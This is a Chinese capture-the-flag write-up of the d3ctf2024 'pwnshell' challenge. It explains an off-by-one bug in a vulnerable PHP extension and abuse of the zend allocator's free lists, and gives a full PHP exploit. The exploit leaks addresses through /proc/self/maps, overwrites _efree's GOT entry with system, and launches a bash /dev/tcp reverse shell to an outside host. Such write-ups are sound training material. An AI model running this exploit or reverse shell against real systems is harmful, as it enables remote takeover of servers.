phppwn是没办法直接交互的,所以最终必须要想办法拿到flag,可以重定向到某个新文件,或者反弹shell

## d3ctf2024-pwnshell

热乎的题目

note的结构大致如下

```c
00000000 node struc ; (sizeof=0x10, align=0x8, copyof_8, variable size)
00000000 ptr dq ?                                ; offset
00000008 len dq ?
00000010 des db 0 dup(?)
00000010 node ends
```

chunklist的结构大致如下

```c
00000000 list struc ; (sizeof=0x10, align=0x8, copyof_9)
00000000                                         ; XREF: .bss:chunkList/r
00000000 ptr dq ?                                ; offset
00000008 inuse dd ?
0000000C db ? ; undefined
0000000D db ? ; undefined
0000000E db ? ; undefined
0000000F db ? ; undefined
00000010 list ends
```

在addHacker中存在off-by-one

```c
    if ( v15[8] == 6 && v14[8] == 6 )
    {
      v5 = 0LL;
      p_inuse = &chunkList[0].inuse;
      while ( *(_BYTE *)p_inuse != 1 )
      {
        ++v5;
        p_inuse += 4;
        if ( v5 == 16 )
          goto LABEL_9;
      }
      v2 = v5;
LABEL_9:
      v7 = &chunkList[v2];
      v8 = (node *)_emalloc(*(_QWORD *)(*(_QWORD *)v14 + 16LL) + 16LL);
      v9 = (char *)_emalloc(*(_QWORD *)(*(_QWORD *)v15 + 16LL));
      v8->ptr = v9;
      v10 = *(_QWORD *)(*(_QWORD *)v15 + 16LL);
      v11 = (const void *)(*(_QWORD *)v15 + 24LL);
      v8->len = v10;
      memcpy(v9, v11, v10);
      v12 = v14;
      memcpy(v8->des, (const void *)(*(_QWORD *)v14 + 24LL), *(_QWORD *)(*(_QWORD *)v14 + 16LL));
      v13 = *(_QWORD *)(*(_QWORD *)v12 + 16LL);
      v7->ptr = (char *)v8;
      v7->inuse = 13;
      v8->des[v13] = 0;//off-by-one
    }
```

off-by-one在zendmm分配器情况下是十分危险的,因为一个page所有的空闲块都会在链上,且没有random_list和hardend_list这样的保护

完全是裸的出现

```c
pwndbg> telescope 0x7ffff5400000 20
00:0000│  0x7ffff5400000 —▸ 0x7ffff5400040 ◂— 0x0
01:0008│  0x7ffff5400008 —▸ 0x7ffff5400000 —▸ 0x7ffff5400040 ◂— 0x0
02:0010│  0x7ffff5400010 —▸ 0x7ffff5400000 —▸ 0x7ffff5400040 ◂— 0x0
03:0018│  0x7ffff5400018 ◂— 0x9300000175
04:0020│  0x7ffff5400020 ◂— 0x0
... ↓     5 skipped
0a:0050│  0x7ffff5400050 ◂— 0x617d8
0b:0058│  0x7ffff5400058 ◂— 0x6a1d8
0c:0060│  0x7ffff5400060 —▸ 0x7ffff548d018 —▸ 0x7ffff548d020 —▸ 0x7ffff548d028 —▸ 0x7ffff548d030 ◂— ...
0d:0068│  0x7ffff5400068 —▸ 0x7ffff5482040 —▸ 0x7ffff5482050 —▸ 0x7ffff5482060 —▸ 0x7ffff5482070 ◂— ...
0e:0070│  0x7ffff5400070 —▸ 0x7ffff54010a8 —▸ 0x7ffff54010c0 —▸ 0x7ffff54010d8 —▸ 0x7ffff54010f0 ◂— ...
0f:0078│  0x7ffff5400078 —▸ 0x7ffff54026c0 —▸ 0x7ffff54026e0 —▸ 0x7ffff5402700 —▸ 0x7ffff5402780 ◂— ...
10:0080│  0x7ffff5400080 —▸ 0x7ffff54687a8 —▸ 0x7ffff54687d0 —▸ 0x7ffff54687f8 —▸ 0x7ffff5468820 ◂— ...
11:0088│  0x7ffff5400088 —▸ 0x7ffff545d330 —▸ 0x7ffff545d360 —▸ 0x7ffff545d390 —▸ 0x7ffff545d3c0 ◂— ...
12:0090│  0x7ffff5400090 —▸ 0x7ffff54563f0 —▸ 0x7ffff5456428 —▸ 0x7ffff5456460 —▸ 0x7ffff5456498 ◂— ...
13:0098│  0x7ffff5400098 —▸ 0x7ffff5473100 —▸ 0x7ffff5473140 —▸ 0x7ffff5473180 —▸ 0x7ffff54731c0 ◂— ...
```

特别注意到0x40的链,其第一个空闲chunkA的地址是00结尾,那么如果使用他来off-by-one则直接可以使得下下个分配出来的chunk又是A

**利用:**

1. 分配一个0x40的chunkA,并触发off-by-one
2. 分配两个0x40的chunk,第二个会覆盖A的ptr指针,写入目标指针
3. 修改chunkA->content的内容,实现任意写,这里选择修改_efree的got表为system
4. 新增一个以需要执行命令为开头的chunk,并删除

利用比较简单,几乎没有费脑的地方

**exp:**

这里选择直接包含`/proc/self/maps`来获取各种基址

```php
<?php
$heap_base = 0;
$libc_base = 0;
$libc = "";
$mbase = "";

function u64($leak){
    $leak = strrev($leak);
    $leak = bin2hex($leak);
    $leak = hexdec($leak);
    return $leak;
}

function p64($addr){
    $addr = dechex($addr);
    $addr = hex2bin($addr);
    $addr = strrev($addr);
    $addr = str_pad($addr, 8, "\x00");
    return $addr;
}

function leakaddr($buffer){
    global $libc,$mbase;
    $p = '/([0-9a-f]+)\-[0-9a-f]+ .* \/usr\/lib\/x86_64-linux-gnu\/libc.so.6/';
    $p1 = '/([0-9a-f]+)\-[0-9a-f]+ .*  \/usr\/local\/lib\/php\/extensions\/no-debug-non-zts-20230831\/vuln.so/';
    preg_match_all($p, $buffer, $libc);
    preg_match_all($p1, $buffer, $mbase);
    return "";
}

function leak(){
    global $libc_base, $module_base, $libc, $mbase;

    ob_start("leakaddr");
    include("/proc/self/maps");
    $buffer = ob_get_contents();
    ob_end_flush();
    leakaddr($buffer);
    $libc_base=hexdec($libc[1][0]);
    $module_base=hexdec($mbase[1][0]);
}
function attack($cmd){
    global $libc_base, $module_base;
    $payload = str_pad(p64($module_base + 0x4038).p64(0xff), 0x40, "\x90");
    $gadget = p64($libc_base + 0x4c490);
    addHacker(str_repeat("\x90", 0x8), str_repeat("\x90", 0x30));
    addHacker($payload, str_repeat("\x90", 0x2f));//下下个chunk也就是,$payload所在chunk又是之前那个,所以现在覆盖了ptr
    addHacker(str_pad($cmd, 0x20, "\x00"), "114514");
    editHacker(0, $gadget);//edit就是在任意写了
}
function main(){
    $cmd = 'bash -c "bash -i >& /dev/tcp/114.514.19.19/810 0>&1"';//= =
    leak();
    attack($cmd);
    removeHacker(2);
}
main();
?>
```
